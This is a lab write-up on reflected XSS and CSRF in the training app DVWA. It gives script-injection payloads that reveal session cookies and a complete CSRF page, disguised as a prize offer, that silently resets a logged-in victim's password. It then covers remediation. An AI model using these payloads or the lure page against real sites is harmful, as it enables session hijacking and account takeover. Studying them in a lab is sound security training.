# Cross-Site Scripting (XSS) & Cross-Site Request Forgery (CSRF) Guide

This guide documents the vulnerability assessment, proof-of-concept exploits, and remediation strategies for Cross-Site Scripting (XSS) and Cross-Site Request Forgery (CSRF) in the Damn Vulnerable Web Application (DVWA).

---

## 👤 Author Information
- **Prepared by**: Shreesha Anand Pujar  
- **LinkedIn**: [Shreesha Anand Pujar](https://www.linkedin.com/in/shreesha-anand-pujar-ba1b96369/)  
- **Date**: August 2025  

---

## 🧪 Cross-Site Scripting (XSS) – Reflected

### 📌 Vulnerability Overview
Reflected XSS occurs when an application receives data in an HTTP request and includes that data within the immediate response in an unsafe way, allowing malicious scripts to execute in the user's browser.

In DVWA (Low Security Level), the input parameter `name` is reflected directly back into the response HTML without any sanitation or escaping:
```php
echo "<pre>Hello " . $_GET[ 'name' ] . "</pre>";
```

### 🔹 Exploitation & Proof of Concept

1. **Basic Alert Box Execution**:
   We input a simple JavaScript payload into the name text field.
   - **Payload**: `<script>alert('XSS')</script>`
   - **Result**: The browser displays an alert box containing "XSS".

   ![Basic XSS Alert](dvwa-screenshots/xss.png)

2. **Session Cookie Disclosure**:
   Attackers can execute scripts to access and steal sensitive session tokens.
   - **Payload**: `<script>alert(document.cookie)</script>`
   - **Result**: The alert box displays the current user's session identifier (`PHPSESSID`) and the security configuration level. If an attacker exfiltrates this token, they can hijack the user's session.

   ![Cookie Disclosure Alert](dvwa-screenshots/cookie_disclosure.png)

---

## 🧪 Cross-Site Request Forgery (CSRF)

### 📌 Vulnerability Overview
CSRF is an attack that forces an end-user to execute unwanted actions on a web application in which they are currently authenticated. 

In DVWA (Low Security Level), the password change function accepts GET parameters and does not use any anti-CSRF tokens or verify the request source.
```php
$password_new = $_GET[ 'password_new' ];
$password_conf = $_GET[ 'password_conf' ];
```

### 🔹 Exploitation & Proof of Concept
An attacker can host a malicious HTML page that automatically sends a request to the vulnerable change password endpoint when visited by the authenticated victim.

**Malicious HTML Payload (Proof of Concept)**:
```html
<!DOCTYPE html>
<html>
<head>
    <title>Claim Your Reward!</title>
</head>
<body>
    <h2>You won a free iPhone!</h2>
    <p>Loading your prize details...</p>
    
    <!-- Hidden image tag performing the GET request to change password -->
    <img src="http://127.0.0.1/DVWA/vulnerabilities/csrf/?password_new=pwned&password_conf=pwned&Change=Change" style="display:none;" />
    
    <!-- Or an automated form submit -->
    <form id="csrfForm" action="http://127.0.0.1/DVWA/vulnerabilities/csrf/" method="GET">
        <input type="hidden" name="password_new" value="pwned" />
        <input type="hidden" name="password_conf" value="pwned" />
        <input type="hidden" name="Change" value="Change" />
    </form>
    <script>
        document.getElementById('csrfForm').submit();
    </script>
</body>
</html>
```

If the victim has an active session on DVWA, opening this page will silently change their password to `pwned` without their knowledge or consent.

![CSRF Exploit Execution](dvwa-screenshots/csrf-exploit-form.png)

---

## 🛡️ Remediation & Mitigation

### For Cross-Site Scripting (XSS)
1. **Context-Aware Output Encoding**:
   Always encode user input before rendering it in the HTML context. Use built-in features such as PHP's `htmlspecialchars()` function:
   ```php
   echo "<pre>Hello " . htmlspecialchars($_GET['name'], ENT_QUOTES, 'UTF-8') . "</pre>";
   ```
2. **Implement HttpOnly Flag for Cookies**:
   Configure the `PHPSESSID` cookie with the `HttpOnly` flag. This prevents client-side scripts (like JavaScript's `document.cookie`) from accessing the session cookie, neutralizing cookie theft via XSS.
3. **Content Security Policy (CSP)**:
   Define strict CSP headers to restrict the sources from which scripts can be loaded and executed.

### For Cross-Site Request Forgery (CSRF)
1. **Anti-CSRF Tokens**:
   Include a unique, cryptographically secure, and unpredictable token with every state-changing request (such as a password change). The server must validate this token before processing the request.
2. **Use POST Requests**:
   Do not use GET requests for state-changing operations. While POST alone does not prevent CSRF, it requires attackers to construct slightly more complex payloads (such as auto-submitting forms rather than simple image tags).
3. **SameSite Cookie Attribute**:
   Set the `SameSite` attribute on cookies to `Strict` or `Lax`. This prevents the browser from sending session cookies along with cross-site requests, blocking CSRF attacks from external domains.
